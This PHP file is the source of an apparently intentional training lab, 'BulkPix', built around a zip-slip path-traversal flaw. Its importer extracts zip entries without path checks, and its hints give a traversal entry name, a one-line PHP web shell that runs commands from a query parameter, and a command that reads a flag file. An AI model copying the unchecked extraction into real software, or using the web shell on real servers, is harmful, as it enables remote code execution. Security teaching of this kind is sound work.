<?php
require __DIR__.'/../lib.php';
$slug  = 'zipslip';
$store = lab_store(__DIR__);
$extract = $store.'/extract';
if (!is_dir($extract)) @mkdir($extract, 0777, true);
$msg = '';
$list = [];

// --- bulk importer: accepts a .zip and extracts each entry using its stored name,
// unsanitised. A crafted entry name can escape the extract directory. ----------------
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['album'])) {
    $name = basename($_FILES['album']['name']);
    $ext  = strtolower(pathinfo($name, PATHINFO_EXTENSION));
    if ($ext !== 'zip') {
        $msg = reject_panel('Only .zip albums are accepted.');
    } else {
        $zip = new ZipArchive();
        if ($zip->open($_FILES['album']['tmp_name']) === true) {
            for ($i = 0; $i < $zip->numFiles; $i++) {
                $entry = $zip->getNameIndex($i);          // raw, may contain ../
                if (substr($entry, -1) === '/') continue; // skip dir entries
                $target = $extract.'/'.$entry;            // <-- no realpath/basename check
                @mkdir(dirname($target), 0777, true);
                @file_put_contents($target, $zip->getFromIndex($i));
                $list[] = $entry;
            }
            $zip->close();
            $msg = stored_panel('/u_zipslip/store/extract/', count($list).' file(s) imported.');
        } else {
            $msg = reject_panel('Could not open that archive.');
        }
    }
}

$css = ':root{--accent:#2dd4bf;--accent-d:#168f82}'
     . '.album{display:grid;grid-template-columns:repeat(6,1fr);gap:9px;margin:14px 0}'
     . '.album .p{aspect-ratio:1;border-radius:8px;border:1px solid var(--border);display:flex;align-items:center;justify-content:center;font-size:20px}';
doc_open('BulkPix', $css);
?>
<div class="lab">
  <div class="scene">
    <svg viewBox="0 0 1040 160" width="100%" height="160" preserveAspectRatio="xMidYMid slice">
      <rect width="1040" height="160" fill="#06201d"/>
      <g transform="translate(90,34)">
        <rect x="0" y="0" width="92" height="104" rx="8" fill="#0a2e2a" stroke="#168f82" stroke-width="2"/>
        <rect x="36" y="0" width="20" height="104" fill="#0c3732"/>
        <?php for($k=0;$k<8;$k++){ ?><rect x="40" y="<?=4+$k*13?>" width="12" height="7" rx="2" fill="#168f82"/><?php } ?>
        <rect x="38" y="44" width="16" height="18" rx="3" fill="#2dd4bf"/>
      </g>
      <?php $ph=[220,340,470,600,730,860]; foreach($ph as $k=>$x){ $ry=30+($k%3)*8; ?>
      <g transform="translate(<?=$x?>,<?=$ry?>) rotate(<?=($k%2?6:-5)?> 60 60)">
        <rect x="0" y="0" width="100" height="96" rx="6" fill="#0c3732" stroke="#145249"/>
        <path d="M12 80 L40 50 L58 66 L78 44 L92 80 Z" fill="#12423b"/>
        <circle cx="34" cy="30" r="9" fill="#2dd4bf" opacity=".6"/>
      </g>
      <?php } ?>
    </svg>
  </div>

  <div class="app">
    <div class="apphead">
      <div class="logo">🗜️</div>
      <div><h1>BulkPix</h1><div class="tagline">import a whole album · upload a .zip of photos</div></div>
      <span class="state <?=is_solved($slug)?'solved':''?>"><?=is_solved($slug)?'solved ✓':'unsolved'?></span>
    </div>

    <?=objective('The importer trusts the names inside the zip. Escape the extract folder, drop a web shell where it runs, and read <code>/flags/zipslip.flag</code>.')?>

    <div class="album">
      <?php foreach(['🏖️','🌄','🐕','🍜','🎸','🏔️','🌸','🚲','☕','🌊','🏙️','🛶'] as $e) echo "<div class=\"p\" style=\"background:linear-gradient(135deg,#0c3732,#06201d)\">$e</div>"; ?>
    </div>

    <div class="pathbox">
      <div class="row"><span class="k">Extracts into</span><span class="v">/var/www/html/u_zipslip/store/<b>extract/</b></span></div>
      <div class="row"><span class="k">Served &amp; executed</span><span class="v">anything under /var/www/html/u_zipslip/ (e.g. <b>/u_zipslip/shell.php</b>)</span></div>
    </div>

    <form class="uform" method="post" enctype="multipart/form-data">
      <input type="file" name="album" accept=".zip" required>
      <button class="btn">Import album</button>
    </form>
    <?=$msg?>

    <?php if ($list): ?>
      <div class="files">
        <?php foreach($list as $f): ?>
        <div class="f"><span class="fi">🖼️</span><span class="fn"><?=htmlspecialchars($f)?></span><span class="fs">imported</span></div>
        <?php endforeach; ?>
      </div>
    <?php endif; ?>

    <?=hints_block([
      'Extraction joins the extract path with each entry name as-is. What if an entry name contains <code>../</code>?',
      'Build a zip whose entry name walks up out of <code>extract/</code> into the web-served lab folder and lands as a <code>.php</code> file.',
      'Entry name <code>../../shell.php</code> with body <code>&lt;?php system($_GET["cmd"]); ?&gt;</code> lands at <code>/u_zipslip/shell.php</code>. Then <code>?cmd=cat /flags/zipslip.flag</code>. (See SOLUTIONS for crafting the zip.)',
    ])?>

    <?=submit_form($slug)?>
    <a class="back" href="/">← all labs</a>
  </div>
</div>
<?php doc_close();
